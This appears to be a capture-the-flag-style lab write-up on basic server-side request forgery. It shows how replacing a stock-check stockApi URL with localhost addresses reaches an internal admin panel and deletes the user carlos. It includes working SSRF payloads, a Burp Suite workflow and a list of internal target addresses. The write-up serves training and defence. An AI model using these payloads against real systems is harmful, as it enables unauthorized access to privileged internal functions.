## 📌 Lab Overview

This lab contains a **stock check** feature that fetches data from an internal system.

The application accepts a user-controlled URL through the `stockApi` parameter.  
This makes it possible to perform **Server-Side Request Forgery (SSRF)** and force the server to send requests to internal resources.

### Goal

Access the internal admin interface through SSRF and delete the user:

```text
carlos
```

---

## 🎯 Target Functionality

The vulnerable endpoint is:

```http
POST /product/stock HTTP/2
```

The request contains a `stockApi` parameter:

```text
stockApi=http%3A%2F%2Fstock.weliketoshop.net%3A8080%2Fproduct%2Fstock%2Fcheck%3FproductId%3D1%26storeId%3D1
```

After URL decoding:

```text
stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

The server uses the supplied URL to make the stock-check request.

---

## 🔍 Identifying the SSRF

The important observation is that the application does not restrict the destination of `stockApi`.

Instead of requesting the legitimate stock service:

```text
http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

we can provide an internal address.

For example:

```text
http://localhost/admin
```

The modified request becomes conceptually:

```http
POST /product/stock HTTP/2

stockApi=http://localhost/admin
```

The application returns:

```http
200 OK
```

This confirms that the application server successfully made a request to the internal service.

---

## 🧠 Why `localhost` Matters

From the attacker's browser:

```text
http://localhost/admin
```

would refer to the attacker's own machine.

But the request is being made **by the vulnerable server**.

Therefore, when the server processes:

```text
stockApi=http://localhost/admin
```

`localhost` refers to the server itself.

This allows us to access resources that may not be directly accessible from the internet.

### Request flow

```text
Attacker
   |
   | POST /product/stock
   | stockApi=http://localhost/admin
   v
Vulnerable Application
   |
   | GET http://localhost/admin
   v
Internal Admin Interface
```

This is the core concept of **SSRF**.

---

## 🔓 Accessing the Admin Interface

After confirming that the internal server can be reached, we can target the admin functionality.

The internal admin endpoint used in the lab is:

```text
http://localhost/admin
```

The deletion endpoint is:

```text
http://localhost/admin/delete?username=carlos
```

Therefore, we set:

```text
stockApi=http://localhost/admin/delete?username=carlos
```

The server then performs the request internally.

Conceptually:

```text
Attacker
   |
   | stockApi=http://localhost/admin/delete?username=carlos
   v
Vulnerable Server
   |
   | GET /admin/delete?username=carlos
   v
Internal Admin Interface
   |
   v
Delete "carlos"
```

The request successfully deletes the user `carlos`, completing the lab.

---

## 🧪 Burp Suite Workflow

### 1. Find the stock check request

Intercept the stock check request:

```http
POST /product/stock HTTP/2
```

Locate:

```text
stockApi=
```

---

### 2. Replace the original URL

Original:

```text
stockApi=http://stock.weliketoshop.net:8080/product/stock/check?productId=1&storeId=1
```

Replace it with:

```text
stockApi=http://localhost/admin
```

Send the request.

A successful response demonstrates that the server can access the internal admin interface.

---

### 3. Identify the admin action

The admin interface exposes the deletion endpoint:

```text
/admin/delete?username=carlos
```

Therefore the final SSRF URL is:

```text
http://localhost/admin/delete?username=carlos
```

---

### 4. Send the final request

Set:

```text
stockApi=http://localhost/admin/delete?username=carlos
```

Send the request.

The server performs the internal request and deletes:

```text
carlos
```

---

## 💡 Vulnerability Explained

The vulnerability exists because the application trusts a user-controlled URL and uses it for a server-side request.

### Unsafe behavior

```text
User input
    ↓
stockApi
    ↓
Server makes HTTP request
    ↓
Attacker controls destination
```

The application should have restricted which hosts and URLs can be requested.

Because it doesn't, an attacker can make the server communicate with internal services.

---

## 🔑 Key Takeaways

### 1. User-controlled URLs are dangerous

Whenever an application accepts something like:

```text
url=
redirect=
callback=
webhook=
stockApi=
imageUrl=
```

check whether the server actually fetches the supplied URL.

---

### 2. Test internal destinations

Common SSRF targets include:

```text
http://localhost
http://127.0.0.1
http://0.0.0.0
```

Also consider internal hostnames and private network addresses when appropriate.

---

### 3. SSRF is about the server's network position

The important question is not:

> "Can my browser access this URL?"

Instead ask:

> "Can the vulnerable server access this URL?"

That difference is the essence of SSRF.

---

### 4. SSRF can reach privileged functionality

SSRF is not limited to reading internal pages.

If the internal service exposes administrative functionality, SSRF may allow an attacker to perform privileged actions.

In this lab:

```text
SSRF
 ↓
localhost
 ↓
/admin
 ↓
/admin/delete
 ↓
delete user
```

---

## 📝 Lab Summary

**Vulnerability:** Server-Side Request Forgery (SSRF)

**Type:** Basic SSRF against the local server

**Injection point:**

```text
POST /product/stock
```

**Parameter:**

```text
stockApi
```

**Internal target:**

```text
http://localhost/admin
```

**Final target:**

```text
http://localhost/admin/delete?username=carlos
```

**Impact:**

The attacker can force the vulnerable server to access an internal administrative interface and perform privileged actions that should not be externally accessible.

---

## 🔬 General SSRF Methodology

```text
1. Find a server-side URL fetcher
          ↓
2. Identify the URL-controlled parameter
          ↓
3. Replace the legitimate URL
          ↓
4. Test localhost/internal destinations
          ↓
5. Confirm server-side access
          ↓
6. Enumerate useful internal endpoints
          ↓
7. Identify privileged functionality
          ↓
8. Test the impact safely
```

### Mental Model

```text
External Request
      ↓
User-controlled URL
      ↓
Vulnerable Server
      ↓
Internal Network
      ↓
Internal Service
      ↓
Sensitive Functionality
```

This is the fundamental SSRF attack chain.